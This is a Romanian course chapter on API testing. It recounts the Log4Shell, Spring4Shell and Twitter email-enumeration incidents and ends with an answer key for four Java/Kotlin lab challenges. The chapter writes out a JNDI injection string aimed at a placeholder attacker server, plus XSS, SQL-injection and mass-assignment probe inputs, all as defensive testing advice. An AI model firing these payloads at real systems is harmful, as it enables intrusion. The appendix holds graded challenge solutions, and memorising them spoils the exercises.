Pe 9 decembrie 2021 a devenit publică o vulnerabilitate în **Log4j 2**, cea mai folosită bibliotecă de logging din lumea Java: **CVE-2021-44228**, cunoscută sub numele de **Log4Shell**. Fusese raportată în privat echipei Apache la sfârșitul lui noiembrie 2021, de un cercetător de securitate de la Alibaba Cloud. A primit scorul maxim de gravitate, 10 din 10.

Mecanismul era aproape incredibil de simplu. Log4j interpreta în mesajele logate niște „căutări” de forma `${...}`, inclusiv căutări JNDI, care puteau încărca și executa cod de pe un server extern. Orice aplicație care loga un text venit de la utilizator (un header `User-Agent`, un nume de utilizator, un mesaj de chat) putea fi făcută să execute cod trimițând un text de forma `${jndi:ldap://server-atacator/...}`. Primele exploatări au fost observate inclusiv prin chat-ul jocului Minecraft. Au fost afectate versiunile 2.0-beta9 până la 2.14.1. Remedierea a venit în mai multe etape (2.15.0, apoi 2.16.0 și 2.17.x), pentru că primele corecturi s-au dovedit incomplete.

![Foto 5 — Rafturi de servere într-un centru de date: Log4j rula, practic, pe toate](/images/sessions/java-kotlin-for-testing/photos/jk_s6_server_racks.jpg)

*Foto 5 — Rafturi de servere într-un centru de date: Log4j rula, practic, pe toate. Sursa: Carl Lender, Wikimedia Commons, licență CC BY 2.0*

**Lecția pentru tester:** orice valoare pe care o trimite clientul ajunge undeva pe server (în log-uri, în baza de date, în e-mailuri). Testele de API trebuie să trimită și date „ostile”, nu doar date valide: header-e foarte lungi, caractere speciale, șiruri de forma `${...}`, `<script>`, `' OR 1=1`. Nu ca să „spargi” aplicația, ci ca să verifici că serverul le tratează ca text obișnuit.

### B.2 Spring4Shell: parametrii care ajungeau unde nu trebuia (martie 2022)

La sfârșitul lui martie 2022 a fost publicată **CVE-2022-22965**, poreclită **Spring4Shell**, în Spring Framework, cel mai popular framework pentru aplicații web Java. Spring are o funcție foarte comodă, **data binding**: parametrii unei cereri HTTP sunt copiați automat în câmpurile unui obiect Java, după nume. Vulnerabilitatea permitea ca, prin nume de parametri special construite, să se ajungă din obiect la clasele interne ale serverului (prin `class.module.classLoader…`) și, în anumite configurații (Java 9 sau mai nou, aplicația instalată ca WAR pe Tomcat), să se scrie un fișier executabil pe server. Corecturile au apărut pe 31 martie 2022, în Spring Framework 5.3.18 și 5.2.20.

**Lecția pentru tester:** maparea automată a cererii pe obiecte (exact ce face Jackson în Capitolul 5, în sens invers) înseamnă că serverul poate accepta câmpuri pe care nimeni nu le-a gândit. Varianta „de zi cu zi” a acestei probleme se numește **mass assignment**: trimiți `"role": "admin"` sau `"likes_count": 999` într-o cerere și verifici dacă serverul le ia în seamă. E exact bonusul din misiunea practică.

### B.3 Twitter: endpoint-ul care confirma cui îi aparține un e-mail (2022)

În ianuarie 2022, un cercetător a raportat prin programul de bug bounty al Twitter o problemă introdusă de o actualizare din iunie 2021: dacă trimiteai unui anumit endpoint o adresă de e-mail sau un număr de telefon, răspunsul îți spunea dacă există un cont asociat și care este acesta, chiar dacă utilizatorul își setase opțiunile de confidențialitate să nu permită asta. Twitter a corectat problema, dar în iulie 2022 a apărut la vânzare o bază de date cu informațiile a aproximativ **5,4 milioane de conturi**, adunate prin această metodă. Pe 5 august 2022, Twitter a confirmat public incidentul.

![Foto 6 — Sediul Twitter din San Francisco](/images/sessions/java-kotlin-for-testing/photos/jk_s6_twitter_hq.jpg)

*Foto 6 — Sediul Twitter din San Francisco. Sursa: Runner1928, Wikimedia Commons, licență CC BY-SA 4.0*

**Lecția pentru tester:** e același tip de problemă pe care l-am discutat la `409 – Email already in use` (user enumeration), doar la scară mare și combinat cu date personale. Un test de API bun nu verifică doar „răspunde corect?”, ci și „răspunde prea mult?”: ce poate afla cineva care trimite automat mii de cereri cu date diferite și compară răspunsurile (sau timpii lor de răspuns).

## **Anexă: Soluțiile provocărilor 🔑**

Soluțiile de mai jos sunt cele de referință din laboratorul LMS. Au trecut toate testele din tabele pe Java 21 și Kotlin 2.0.21 reale și în motorul de testare al LMS-ului.

### Provocarea 1: Header-ul Authorization Este Corect?

**Soluție – Java:**

```java
public class AuthHeader {
    public static boolean isValidBearerHeader(String header) {
        if (header == null || !header.startsWith("Bearer ")) {
            return false;
        }
        String token = header.substring(7).trim();
        return !token.equals("");
    }
}
```

**Soluție – Kotlin:**

```kotlin
fun isValidBearerHeader(header: String?): Boolean {
    if (header == null || !header.startsWith("Bearer ")) {
        return false
    }
    val token = header.substring(7).trim()
    return token != ""
}
```

### Provocarea 2: Extrage un Câmp Text din Răspunsul JSON

**Soluție – Java:**

```java
public class JsonField {
    public static String extractJsonString(String json, String field) {
        String key = "\"" + field + "\":\"";
        var parts = json.split(key);
        if (parts.length < 2) {
            return null;
        }
        return parts[1].split("\"")[0];
    }
}
```

**Soluție – Kotlin:**

```kotlin
fun extractJsonString(json: String, field: String): String? {
    val key = "\"" + field + "\":\""
    val parts = json.split(key)
    if (parts.size < 2) {
        return null
    }
    return parts[1].split("\"")[0]
}
```

### Provocarea 3: Toate Răspunsurile Respectă SLA-ul?

**Soluție – Java:**

```java
import java.util.List;

public class SlaGuard {
    public static boolean allWithinSla(List<Integer> timesMs, int slaMs) {
        if (timesMs.size() == 0) {
            return false;
        }
        for (int t : timesMs) {
            if (t > slaMs) {
                return false;
            }
        }
        return true;
    }
}
```

**Soluție – Kotlin:**

```kotlin
fun allWithinSla(timesMs: List<Int>, slaMs: Int): Boolean {
    if (timesMs.size == 0) {
        return false
    }
    for (t in timesMs) {
        if (t > slaMs) {
            return false
        }
    }
    return true
}
```

### Provocarea 4: Codul de Stare Se Potrivește cu Așteptarea?

**Soluție – Java:**

```java
public class StatusExpectation {
    public static boolean statusMatches(String expected, int actual) {
        String actualText = "" + actual;
        if (expected.endsWith("xx")) {
            return actualText.substring(0, 1).equals(expected.substring(0, 1));
        }
        return expected.equals(actualText);
    }
}
```

**Soluție – Kotlin:**

```kotlin
fun statusMatches(expected: String, actual: Int): Boolean {
    val actualText = "" + actual
    if (expected.endsWith("xx")) {
        return actualText.substring(0, 1) == expected.substring(0, 1)
    }
    return expected == actualText
}
```
